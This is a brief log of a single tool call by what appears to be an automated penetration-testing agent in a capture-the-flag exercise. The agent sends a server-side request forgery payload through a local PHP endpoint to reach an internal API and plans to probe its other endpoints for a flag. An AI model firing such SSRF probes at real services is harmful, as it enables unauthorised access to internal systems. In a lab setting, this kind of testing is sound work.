# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if sku_validation returns data or accepts parameters","directly_call_identifier":"ssrf_probe_sku_validation","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/sku_validation","redirect-times":3,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"content":"通过SSRF访问内部API的3个端点(/sku_transfer, /sku_validation, /sku_process)获取更多信息或flag","id":"explore_internal_api_endpoints","op":"doing"}]}
```

